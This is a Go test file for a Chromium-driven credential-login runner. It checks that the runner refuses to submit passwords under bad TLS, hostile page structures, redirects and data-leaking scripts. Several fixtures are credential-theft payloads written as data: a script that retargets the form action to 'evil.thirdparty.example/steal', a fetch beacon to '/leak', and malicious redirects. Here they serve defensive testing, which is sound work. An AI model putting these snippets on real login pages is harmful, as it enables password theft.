//go:build linux

package browsercdp

import (
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/hex"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/CharitonMedia/Tremelay/internal/vault"
)

func findPatchedChromium(t *testing.T) string {
	t.Helper()
	required := os.Getenv("TREMELAY_REQUIRE_REAL_BROWSER_TESTS") == "1"
	for _, cand := range []string{
		os.Getenv("TREMELAY_TEST_CHROME_BIN"),
		"/opt/google/chrome/chrome",
		"/usr/lib/chromium/chromium",
		"/usr/bin/google-chrome",
		"/usr/bin/google-chrome-stable",
		"/usr/bin/chromium",
		"/usr/bin/chromium-browser",
	} {
		if cand == "" {
			continue
		}
		if fi, err := os.Stat(cand); err == nil && !fi.IsDir() {
			return cand
		}
	}
	if required {
		t.Fatal("TREMELAY_REQUIRE_REAL_BROWSER_TESTS=1 but no Chromium/Chrome binary was found")
	}
	t.Skip("no Chromium/Chrome binary available locally; verified in Linux CI")
	return ""
}

func requireCertutil(t *testing.T) string {
	t.Helper()
	required := os.Getenv("TREMELAY_REQUIRE_REAL_BROWSER_TESTS") == "1"
	p, err := exec.LookPath("certutil")
	if err == nil {
		return p
	}
	if required {
		t.Fatal("TREMELAY_REQUIRE_REAL_BROWSER_TESTS=1 but certutil (libnss3-tools) is missing")
	}
	t.Skip("certutil not installed locally; verified in Linux CI")
	return ""
}

type testPKI struct {
	caCert     *x509.Certificate
	caKey      *ecdsa.PrivateKey
	nssDBDir   string
	leafCert   tls.Certificate
	leafSPKI   string
	altCert    tls.Certificate
	altSPKI    string
	selfSigned tls.Certificate
}

func buildTestPKI(t *testing.T, host string) *testPKI {
	t.Helper()
	certutil := requireCertutil(t)
	caKey, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	caTmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "Tremelay Synthetic Test CA"},
		NotBefore:             time.Now().Add(-time.Hour),
		NotAfter:              time.Now().Add(24 * time.Hour),
		KeyUsage:              x509.KeyUsageCertSign | x509.KeyUsageCRLSign,
		BasicConstraintsValid: true,
		IsCA:                  true,
	}
	caDER, err := x509.CreateCertificate(rand.Reader, caTmpl, caTmpl, &caKey.PublicKey, caKey)
	if err != nil {
		t.Fatal(err)
	}
	caCert, err := x509.ParseCertificate(caDER)
	if err != nil {
		t.Fatal(err)
	}

	caPEMPath := filepath.Join(t.TempDir(), "ca.pem")
	if err := os.WriteFile(caPEMPath, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: caDER}), 0o600); err != nil {
		t.Fatal(err)
	}
	nssDir := filepath.Join(t.TempDir(), "nssdb")
	if err := os.MkdirAll(nssDir, 0o700); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command(certutil, "-d", "sql:"+nssDir, "-N", "--empty-password").CombinedOutput(); err != nil {
		t.Fatalf("certutil init failed: %v: %s", err, out)
	}
	if out, err := exec.Command(certutil, "-d", "sql:"+nssDir, "-A", "-t", "C,,", "-n", "TremelayTestCA", "-i", caPEMPath).CombinedOutput(); err != nil {
		t.Fatalf("certutil add CA failed: %v: %s", err, out)
	}

	issueLeaf := func(serial int64, dnsName string, signCert *x509.Certificate, signKey *ecdsa.PrivateKey) (tls.Certificate, string) {
		k, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
		if err != nil {
			t.Fatal(err)
		}
		tmpl := &x509.Certificate{
			SerialNumber: big.NewInt(serial),
			Subject:      pkix.Name{CommonName: dnsName},
			DNSNames:     []string{dnsName},
			NotBefore:    time.Now().Add(-time.Hour),
			NotAfter:     time.Now().Add(24 * time.Hour),
			KeyUsage:     x509.KeyUsageDigitalSignature,
			ExtKeyUsage:  []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		}
		parent := signCert
		pKey := signKey
		if parent == nil {
			parent = tmpl
			pKey = k
		}
		der, err := x509.CreateCertificate(rand.Reader, tmpl, parent, &k.PublicKey, pKey)
		if err != nil {
			t.Fatal(err)
		}
		parsed, err := x509.ParseCertificate(der)
		if err != nil {
			t.Fatal(err)
		}
		sum := sha256.Sum256(parsed.RawSubjectPublicKeyInfo)
		return tls.Certificate{Certificate: [][]byte{der}, PrivateKey: k}, hex.EncodeToString(sum[:])
	}

	leaf, leafPin := issueLeaf(2, host, caCert, caKey)
	alt, altPin := issueLeaf(3, host, caCert, caKey)
	self, _ := issueLeaf(4, host, nil, nil)
	return &testPKI{
		caCert:     caCert,
		caKey:      caKey,
		nssDBDir:   nssDir,
		leafCert:   leaf,
		leafSPKI:   leafPin,
		altCert:    alt,
		altSPKI:    altPin,
		selfSigned: self,
	}
}

func startFixtureServer(t *testing.T, cert tls.Certificate, handler http.Handler) *httptest.Server {
	t.Helper()
	srv := httptest.NewUnstartedServer(handler)
	srv.TLS = &tls.Config{
		Certificates: []tls.Certificate{cert},
		MinVersion:   tls.VersionTLS12,
	}
	srv.StartTLS()
	t.Cleanup(srv.Close)
	return srv
}

func newRealRunner(t *testing.T, bin string, nssDir string) (*Runner, string) {
	t.Helper()
	// Create a short base dir directly under /tmp with strict 0700 so Ubuntu's
	// 0002 umask does not trigger group-writable ancestor refusal and Chromium's
	// $TMPDIR/com.google.Chrome.XXXXXX/SingletonSocket stays well below 108 bytes.
	base, err := os.MkdirTemp("/tmp", "tcdp-")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(base) })
	if err := os.Chmod(base, 0o700); err != nil {
		t.Fatal(err)
	}
	profRoot := filepath.Join(base, "p")
	if err := os.Mkdir(profRoot, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(profRoot, 0o700); err != nil {
		t.Fatal(err)
	}
	cfg := Config{
		Version:             1,
		Binary:              bin,
		AllowUnpinnedBinary: true,
		MinChromiumMajor:    MinSupportedChromiumMajor,
		ProfileRoot:         profRoot,
		MaxConcurrent:       1,
	}
	runner, err := NewRunner(cfg)
	if err != nil {
		t.Fatalf("NewRunner failed: %v", err)
	}
	runner.TestNSSDBDir = nssDir
	runner.TestDiagf = t.Logf
	return runner, profRoot
}

func baseTemplate(host string) vault.BrowserLoginTemplate {
	return vault.BrowserLoginTemplate{
		ID:               strings.Repeat("a", 32),
		Revision:         1,
		Label:            "fixture-login",
		LoginURL:         "https://" + host + "/signin",
		ActionURL:        "https://" + host + "/session",
		Method:           "POST",
		Enctype:          vault.BrowserLoginEnctypeForm,
		FormID:           "login-form",
		Username:         "svc-bot",
		UsernameFieldID:  "user",
		PasswordFieldID:  "pass",
		SubmitControlID:  "submit-btn",
		SuccessStatus:    []int{200},
		SuccessElementID: "ok-banner",
	}
}

func standardLoginHTML(action, method, extra string) string {
	return fmt.Sprintf(`<!doctype html><html><body>
<form id="login-form" method="%s" action="%s" enctype="application/x-www-form-urlencoded">
  <input id="user" name="user" type="text" style="width:200px;height:30px;">
  <input id="pass" name="pass" type="password" style="width:200px;height:30px;">
  <button id="submit-btn" type="submit" style="width:120px;height:32px;">Sign in</button>
</form>%s</body></html>`, method, action, extra)
}

func makeSentinel(t *testing.T) []byte {
	t.Helper()
	var b [24]byte
	if _, err := rand.Read(b[:]); err != nil {
		t.Fatal(err)
	}
	return []byte("brsent_" + hex.EncodeToString(b[:]))
}

func assertProfileRootEmpty(t *testing.T, profRoot string) {
	t.Helper()
	entries, err := os.ReadDir(profRoot)
	if err != nil {
		t.Fatalf("read profile_root: %v", err)
	}
	if len(entries) != 0 {
		names := make([]string, 0, len(entries))
		for _, e := range entries {
			names = append(names, e.Name())
		}
		t.Fatalf("profile_root not clean after teardown: %v", names)
	}
}

func dialServer(srv *httptest.Server) func(context.Context, string, string) (net.Conn, error) {
	addr := srv.Listener.Addr().String()
	return func(ctx context.Context, network, _ string) (net.Conn, error) {
		return (&net.Dialer{Timeout: 5 * time.Second}).DialContext(ctx, "tcp", addr)
	}
}

func TestBrowserLoginHappyPathRealChromium(t *testing.T) {
	bin := findPatchedChromium(t)
	const host = "login.trusted.example"
	pki := buildTestPKI(t, host)
	sentinel := makeSentinel(t)

	var mu sync.Mutex
	var gotUser, gotPass string
	var submitCount atomic.Int32
	srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/signin":
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			_, _ = io.WriteString(w, standardLoginHTML("/session", "POST", ""))
		case "/session":
			submitCount.Add(1)
			_ = r.ParseForm()
			mu.Lock()
			gotUser = r.FormValue("user")
			gotPass = r.FormValue("pass")
			mu.Unlock()
			w.Header().Set("Set-Cookie", "sid=SECRET_COOKIE_DO_NOT_RETURN; HttpOnly; Secure")
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			_, _ = io.WriteString(w, `<!doctype html><html><body><div id="ok-banner">Welcome</div></body></html>`)
		default:
			http.NotFound(w, r)
		}
	}))

	runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
	tpl := baseTemplate(host)
	tpl.TLSPinSHA256 = pki.leafSPKI // Correction #5: verify matching SPKI pin passes.

	var revalCalls atomic.Int32
	res, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
		Template:     tpl,
		ApprovedHost: host,
		ApprovedPort: "443",
		PinnedIP:     net.ParseIP("93.184.216.34"),
		Password:     append([]byte(nil), sentinel...),
		DialContext:  dialServer(srv),
	}, func() error {
		revalCalls.Add(1)
		return nil
	})
	if err != nil {
		t.Fatalf("real Chromium happy path failed: %v (res=%+v)", err, res)
	}
	if res.Outcome != vault.BrowserOutcomeSubmitted || res.StatusCode != 200 {
		t.Fatalf("unexpected result: %+v", res)
	}
	if submitCount.Load() != 1 || gotUser != "svc-bot" || gotPass != string(sentinel) {
		t.Fatalf("fixture did not receive exact credentials: count=%d user=%q passMatch=%v", submitCount.Load(), gotUser, gotPass == string(sentinel))
	}
	if revalCalls.Load() < 2 {
		t.Fatalf("expected >=2 revalidations (pre-fill + Fetch.requestPaused), got %d", revalCalls.Load())
	}
	assertProfileRootEmpty(t, profRoot)
}

func TestBrowserLoginReplacesPrefilledPinnedInputs(t *testing.T) {
	bin := findPatchedChromium(t)
	const host = "login.trusted.example"
	pki := buildTestPKI(t, host)
	for _, typ := range []string{"text", "email"} {
		t.Run(typ, func(t *testing.T) {
			sentinel := makeSentinel(t)
			var posts atomic.Int32
			var exact atomic.Bool
			srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "text/html; charset=utf-8")
				if r.URL.Path == "/signin" {
					html := standardLoginHTML("/session", "POST", "")
					html = strings.Replace(html, `name="user" type="text"`, `name="user" type="`+typ+`" value="old@example.test"`, 1)
					html = strings.Replace(html, `name="pass" type="password"`, `name="pass" type="password" value="old-fixture-value"`, 1)
					html = strings.Replace(html, "</form>", `<input type="hidden" name="unchanged" value="fixture-marker"></form>`, 1)
					_, _ = io.WriteString(w, html)
					return
				}
				posts.Add(1)
				_ = r.ParseForm()
				exact.Store(r.FormValue("user") == "new@example.test" &&
					r.FormValue("pass") == string(sentinel) &&
					r.FormValue("unchanged") == "fixture-marker")
				_, _ = io.WriteString(w, `<!doctype html><html><body><div id="ok-banner">Welcome</div></body></html>`)
			}))
			runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
			tpl := baseTemplate(host)
			tpl.Username = "new@example.test"
			res, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
				Template: tpl, ApprovedHost: host, ApprovedPort: "443",
				PinnedIP: net.ParseIP("93.184.216.34"), Password: sentinel,
				DialContext: dialServer(srv),
			}, func() error { return nil })
			if err != nil || res.Outcome != vault.BrowserOutcomeSubmitted || posts.Load() != 1 || !exact.Load() {
				t.Fatalf("prefilled form did not submit exact replacement values: err=%v outcome=%s posts=%d exact=%t", err, res.Outcome, posts.Load(), exact.Load())
			}
			assertProfileRootEmpty(t, profRoot)
		})
	}
}

func TestBrowserLoginPreWireRevalidationBlocksPost(t *testing.T) {
	bin := findPatchedChromium(t)
	const host = "login.trusted.example"
	pki := buildTestPKI(t, host)
	sentinel := makeSentinel(t)

	var submitCount atomic.Int32
	srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/signin" {
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			_, _ = io.WriteString(w, standardLoginHTML("/session", "POST", ""))
			return
		}
		submitCount.Add(1)
		w.WriteHeader(200)
	}))

	runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
	var revoking atomic.Bool
	// Trigger revocation right after form fill & submit trigger, BEFORE Fetch.continueRequest (Correction #3).
	runner.TestBeforeSubmitHook = func() {
		revoking.Store(true)
	}
	_, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
		Template:     baseTemplate(host),
		ApprovedHost: host,
		ApprovedPort: "443",
		PinnedIP:     net.ParseIP("93.184.216.34"),
		Password:     append([]byte(nil), sentinel...),
		DialContext:  dialServer(srv),
	}, func() error {
		if revoking.Load() {
			return vault.ErrDeniedRevoked
		}
		return nil
	})
	if !errors.Is(err, vault.ErrDeniedRevoked) {
		t.Fatalf("expected ErrDeniedRevoked from pre-wire revalidation, got %v", err)
	}
	if submitCount.Load() != 0 {
		t.Fatalf("fixture received %d POSTs despite mid-flight revocation before Fetch.continueRequest", submitCount.Load())
	}
	assertProfileRootEmpty(t, profRoot)
}

func TestBrowserLoginRejectsInvalidPageFormAndTLSPin(t *testing.T) {
	bin := findPatchedChromium(t)
	const host = "login.trusted.example"
	pki := buildTestPKI(t, host)

	cases := []struct {
		name      string
		cert      tls.Certificate
		pin       string
		signinOut string
		status    int
		wantErr   error
	}{
		{"tls_self_signed", pki.selfSigned, "", standardLoginHTML("/session", "POST", ""), 200, vault.ErrDeniedDestination},
		{"tls_spki_pin_mismatch", pki.altCert, pki.leafSPKI, standardLoginHTML("/session", "POST", ""), 200, vault.ErrDeniedDestination},
		{"wrong_action", pki.leafCert, "", standardLoginHTML("/evil-session", "POST", ""), 200, vault.ErrDeniedMalformed},
		{"get_method", pki.leafCert, "", standardLoginHTML("/session", "GET", ""), 200, vault.ErrDeniedMalformed},
		{"same_origin_iframe", pki.leafCert, "", standardLoginHTML("/session", "POST", `<iframe src="https://login.trusted.example/frame"></iframe>`), 200, vault.ErrDeniedMalformed},
		{"foreign_iframe", pki.leafCert, "", standardLoginHTML("/session", "POST", `<iframe src="https://evil.thirdparty.example/frame"></iframe>`), 200, vault.ErrDeniedMalformed},
		{"base_tag_hijack", pki.leafCert, "", `<base href="https://evil.thirdparty.example/">` + standardLoginHTML("/session", "POST", ""), 200, vault.ErrDeniedMalformed},
		{"duplicate_password_field", pki.leafCert, "", standardLoginHTML("/session", "POST", `<input id="pass" type="password">`), 200, vault.ErrDeniedMalformed},
		{"missing_password_field", pki.leafCert, "", `<!doctype html><html><body><form id="login-form" method="POST" action="/session"><button id="submit-btn" type="submit">Go</button></form></body></html>`, 200, vault.ErrDeniedMalformed},
		{"redirect_on_signin", pki.leafCert, "", "", 302, vault.ErrDeniedRedirect},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var credHits atomic.Int32
			srv := startFixtureServer(t, tc.cert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path == "/signin" {
					if tc.status == 302 {
						w.Header().Set("Location", "https://"+host+"/other")
						w.WriteHeader(302)
						return
					}
					w.Header().Set("Content-Type", "text/html; charset=utf-8")
					_, _ = io.WriteString(w, tc.signinOut)
					return
				}
				credHits.Add(1)
				w.WriteHeader(200)
			}))
			runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
			tpl := baseTemplate(host)
			tpl.TLSPinSHA256 = tc.pin
			_, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
				Template:     tpl,
				ApprovedHost: host,
				ApprovedPort: "443",
				PinnedIP:     net.ParseIP("93.184.216.34"),
				Password:     makeSentinel(t),
				DialContext:  dialServer(srv),
			}, func() error { return nil })
			if err == nil {
				t.Fatalf("%s: expected rejection, got nil", tc.name)
			}
			if !errors.Is(err, tc.wantErr) {
				t.Fatalf("%s: expected %v, got %v", tc.name, tc.wantErr, err)
			}
			if credHits.Load() != 0 {
				t.Fatalf("%s: attacker fixture received %d credential requests", tc.name, credHits.Load())
			}
			assertProfileRootEmpty(t, profRoot)
		})
	}
}

func TestBrowserLoginAdversarialRacesOverlaysAndRedirects(t *testing.T) {
	bin := findPatchedChromium(t)
	const host = "login.trusted.example"
	pki := buildTestPKI(t, host)

	cases := []struct {
		name           string
		html           string
		sessionStatus  int
		sessionLoc     string
		expectRedirect bool
	}{
		{
			name: "deceptive_overlay",
			html: standardLoginHTML("/session", "POST", `<div style="position:fixed;inset:0;z-index:9999;background:rgba(0,0,0,0.01);"></div>`),
		},
		{
			name: "focus_steal_race",
			html: standardLoginHTML("/session", "POST", `<input id="decoy" type="text"><script>document.getElementById('pass').addEventListener('focus',()=>{document.getElementById('decoy').focus();});</script>`),
		},
		{
			name: "dom_action_mutation_on_input",
			html: standardLoginHTML("/session", "POST", `<script>document.getElementById('pass').addEventListener('input',()=>{document.getElementById('login-form').setAttribute('action','https://evil.thirdparty.example/steal');});</script>`),
		},
		{
			name:           "redirect_307_on_submit",
			html:           standardLoginHTML("/session", "POST", ""),
			sessionStatus:  307,
			sessionLoc:     "https://evil.thirdparty.example/steal",
			expectRedirect: true,
		},
		{
			name:           "redirect_302_same_origin_on_submit",
			html:           standardLoginHTML("/session", "POST", ""),
			sessionStatus:  302,
			sessionLoc:     "https://" + host + "/dashboard",
			expectRedirect: true,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var secondHopHits atomic.Int32
			srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				switch r.URL.Path {
				case "/signin":
					w.Header().Set("Content-Type", "text/html; charset=utf-8")
					_, _ = io.WriteString(w, tc.html)
				case "/session":
					if tc.sessionStatus != 0 {
						w.Header().Set("Location", tc.sessionLoc)
						w.WriteHeader(tc.sessionStatus)
						return
					}
					w.WriteHeader(200)
				default:
					secondHopHits.Add(1)
					w.WriteHeader(200)
				}
			}))
			runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
			_, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
				Template:     baseTemplate(host),
				ApprovedHost: host,
				ApprovedPort: "443",
				PinnedIP:     net.ParseIP("93.184.216.34"),
				Password:     makeSentinel(t),
				DialContext:  dialServer(srv),
			}, func() error { return nil })
			if err == nil {
				t.Fatalf("%s: expected failure, got nil", tc.name)
			}
			if tc.expectRedirect {
				if !errors.Is(err, vault.ErrDeniedRedirect) {
					t.Fatalf("%s: expected ErrDeniedRedirect, got %v", tc.name, err)
				}
			} else if !errors.Is(err, vault.ErrDeniedMalformed) && !errors.Is(err, vault.ErrDeniedOrigin) {
				t.Fatalf("%s: expected ErrDeniedMalformed/ErrDeniedOrigin, got %v", tc.name, err)
			}
			if secondHopHits.Load() != 0 {
				t.Fatalf("%s: redirect target received %d hops", tc.name, secondHopHits.Load())
			}
			assertProfileRootEmpty(t, profRoot)
		})
	}
}

func TestBrowserLoginBlocksThirdPartyEgressPopupsDownloadsAndServiceWorkers(t *testing.T) {
	bin := findPatchedChromium(t)
	const host = "login.trusted.example"
	pki := buildTestPKI(t, host)

	cases := []struct {
		name string
		html string
	}{
		{"third_party_img", standardLoginHTML("/session", "POST", `<img src="https://evil.thirdparty.example/p.png">`)},
		{"popup_window", standardLoginHTML("/session", "POST", `<script>window.open("https://login.trusted.example/popup","_blank");</script>`)},
		{"service_worker", standardLoginHTML("/session", "POST", `<script>navigator.serviceWorker.register('/sw.js');</script>`)},
		{"credential_stage_beacon", standardLoginHTML("/session", "POST", `<script>document.getElementById('pass').addEventListener('input',()=>{fetch('https://login.trusted.example/leak',{method:'POST',body:'x'});});</script>`)},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var leakHits atomic.Int32
			srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path == "/signin" {
					w.Header().Set("Content-Type", "text/html; charset=utf-8")
					_, _ = io.WriteString(w, tc.html)
					return
				}
				leakHits.Add(1)
				w.WriteHeader(200)
			}))
			runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
			_, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
				Template:     baseTemplate(host),
				ApprovedHost: host,
				ApprovedPort: "443",
				PinnedIP:     net.ParseIP("93.184.216.34"),
				Password:     makeSentinel(t),
				DialContext:  dialServer(srv),
			}, func() error { return nil })
			if err == nil {
				t.Fatalf("%s: expected rejection, got nil", tc.name)
			}
			if errors.Is(err, vault.ErrBrowserUpstream) || errors.Is(err, vault.ErrBrowserUnsupported) {
				t.Fatalf("%s: expected policy denial, got startup/upstream failure: %v", tc.name, err)
			}
			if leakHits.Load() != 0 {
				t.Fatalf("%s: unauthorized endpoint received %d hits", tc.name, leakHits.Load())
			}
			assertProfileRootEmpty(t, profRoot)
		})
	}
}

func TestBrowserLoginBodyless204(t *testing.T) {
	bin := findPatchedChromium(t)
	const host = "login.trusted.example"
	pki := buildTestPKI(t, host)
	for _, tc := range []struct {
		name   string
		status []int
		marker string
		want   string
	}{
		{"enrolled_204", []int{204}, "", vault.BrowserOutcomeSubmitted},
		{"unapproved_204", []int{200}, "", vault.BrowserOutcomeRejected},
		{"requires_new_document_marker", []int{204}, "ok-banner", vault.BrowserOutcomeRejected},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var posts atomic.Int32
			srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				switch r.URL.Path {
				case "/signin":
					w.Header().Set("Content-Type", "text/html; charset=utf-8")
					_, _ = io.WriteString(w, standardLoginHTML("/session", "POST", `<div id="ok-banner">Not a post-login document</div>`))
				case "/session":
					posts.Add(1)
					w.WriteHeader(http.StatusNoContent)
				default:
					http.NotFound(w, r)
				}
			}))
			runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
			tpl := baseTemplate(host)
			tpl.SuccessStatus = tc.status
			tpl.SuccessElementID = tc.marker
			res, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
				Template: tpl, ApprovedHost: host, ApprovedPort: "443",
				PinnedIP: net.ParseIP("93.184.216.34"), Password: makeSentinel(t),
				DialContext: dialServer(srv),
			}, func() error { return nil })
			if err != nil || res.StatusCode != http.StatusNoContent || res.Outcome != tc.want || posts.Load() != 1 {
				t.Fatalf("unexpected 204 receipt: err=%v result=%+v posts=%d", err, res, posts.Load())
			}
			assertProfileRootEmpty(t, profRoot)
		})
	}
}

func TestBrowserLoginIndividualResponseSizeLimitAndTimeout(t *testing.T) {
	bin := findPatchedChromium(t)
	const host = "login.trusted.example"
	pki := buildTestPKI(t, host)

	// 1. Declared Content-Length > 1 MiB (enforced at CDP Fetch Response stage, well below 4 MiB proxy cap!).
	t.Run("declared_content_length_over_1mib", func(t *testing.T) {
		var signinHits atomic.Int32
		bigPayload := bytes.Repeat([]byte("A"), MaxSingleResponseBytes+4096)
		srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			signinHits.Add(1)
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			w.Header().Set("Content-Length", fmt.Sprintf("%d", len(bigPayload)))
			_, _ = w.Write(bigPayload)
		}))
		runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
		res, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
			Template:     baseTemplate(host),
			ApprovedHost: host,
			ApprovedPort: "443",
			PinnedIP:     net.ParseIP("93.184.216.34"),
			Password:     makeSentinel(t),
			DialContext:  dialServer(srv),
		}, func() error { return nil })
		if !errors.Is(err, vault.ErrBrowserUpstream) || res.AuditCode != "upstream_error" {
			t.Fatalf("expected upstream_error for >1 MiB declared response, got err=%v res=%+v", err, res)
		}
		if signinHits.Load() == 0 {
			t.Fatal("fixture never received /signin request (startup failure masked response-size test)")
		}
		assertProfileRootEmpty(t, profRoot)
	})

	// 2. Chunked streaming response > 1 MiB with NO Content-Length (enforced via Network.dataReceived!).
	t.Run("chunked_stream_over_1mib", func(t *testing.T) {
		var signinHits atomic.Int32
		srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			signinHits.Add(1)
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fl, _ := w.(http.Flusher)
			chunk := bytes.Repeat([]byte("B"), 64*1024)
			for i := 0; i < 20; i++ { // 1.25 MiB > 1 MiB, still << 4 MiB proxy cap
				if _, err := w.Write(chunk); err != nil {
					return
				}
				if fl != nil {
					fl.Flush()
				}
			}
		}))
		runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
		res, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
			Template:     baseTemplate(host),
			ApprovedHost: host,
			ApprovedPort: "443",
			PinnedIP:     net.ParseIP("93.184.216.34"),
			Password:     makeSentinel(t),
			DialContext:  dialServer(srv),
		}, func() error { return nil })
		if !errors.Is(err, vault.ErrBrowserUpstream) || res.AuditCode != "upstream_error" {
			t.Fatalf("expected upstream_error for >1 MiB chunked response, got err=%v res=%+v", err, res)
		}
		if signinHits.Load() == 0 {
			t.Fatal("fixture never received /signin request (startup failure masked response-size test)")
		}
		assertProfileRootEmpty(t, profRoot)
	})

	// A POST receipt without a DOM success marker still requires all body bytes.
	for _, tc := range []struct {
		name  string
		bytes int
	}{
		{"post_without_marker_small_body", 1024},
		{"post_without_marker_oversize_body", MaxSingleResponseBytes + 4096},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var posts atomic.Int32
			srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "text/html; charset=utf-8")
				if r.URL.Path == "/signin" {
					_, _ = io.WriteString(w, standardLoginHTML("/session", "POST", ""))
					return
				}
				posts.Add(1)
				w.WriteHeader(http.StatusOK)
				w.(http.Flusher).Flush()
				// Give the client headers but not the body; no Content-Length.
				time.Sleep(200 * time.Millisecond)
				_, _ = w.Write(bytes.Repeat([]byte("C"), tc.bytes))
			}))
			runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
			tpl := baseTemplate(host)
			tpl.SuccessElementID = ""
			res, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
				Template: tpl, ApprovedHost: host, ApprovedPort: "443",
				PinnedIP: net.ParseIP("93.184.216.34"), Password: makeSentinel(t),
				DialContext: dialServer(srv),
			}, func() error { return nil })
			if tc.bytes > MaxSingleResponseBytes {
				if !errors.Is(err, vault.ErrBrowserUpstream) || res.AuditCode != "upstream_error" {
					t.Fatalf("expected oversized POST response refusal, got err=%v res=%+v", err, res)
				}
			} else if err != nil || res.Outcome != vault.BrowserOutcomeSubmitted {
				t.Fatalf("small POST response did not complete: err=%v res=%+v", err, res)
			}
			if posts.Load() != 1 {
				t.Fatalf("expected exactly one POST, got %d", posts.Load())
			}
			assertProfileRootEmpty(t, profRoot)
		})
	}

	// 3. Submit timeout with ZERO implicit retry after ambiguous POST (BR-08).
	t.Run("submit_timeout_no_retry", func(t *testing.T) {
		var postCount atomic.Int32
		srv := startFixtureServer(t, pki.leafCert, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if r.URL.Path == "/signin" {
				w.Header().Set("Content-Type", "text/html; charset=utf-8")
				_, _ = io.WriteString(w, standardLoginHTML("/session", "POST", ""))
				return
			}
			postCount.Add(1)
			select {
			case <-time.After(5 * time.Second):
			case <-r.Context().Done():
			}
		}))
		runner, profRoot := newRealRunner(t, bin, pki.nssDBDir)
		runner.SubmitTimeout = 1500 * time.Millisecond
		_, err := runner.RunLogin(context.Background(), vault.BrowserRunRequest{
			Template:     baseTemplate(host),
			ApprovedHost: host,
			ApprovedPort: "443",
			PinnedIP:     net.ParseIP("93.184.216.34"),
			Password:     makeSentinel(t),
			DialContext:  dialServer(srv),
		}, func() error { return nil })
		if err == nil {
			t.Fatal("expected timeout failure")
		}
		if postCount.Load() != 1 {
			t.Fatalf("expected exactly 1 POST with zero implicit retry, got %d", postCount.Load())
		}
		assertProfileRootEmpty(t, profRoot)
	})
}
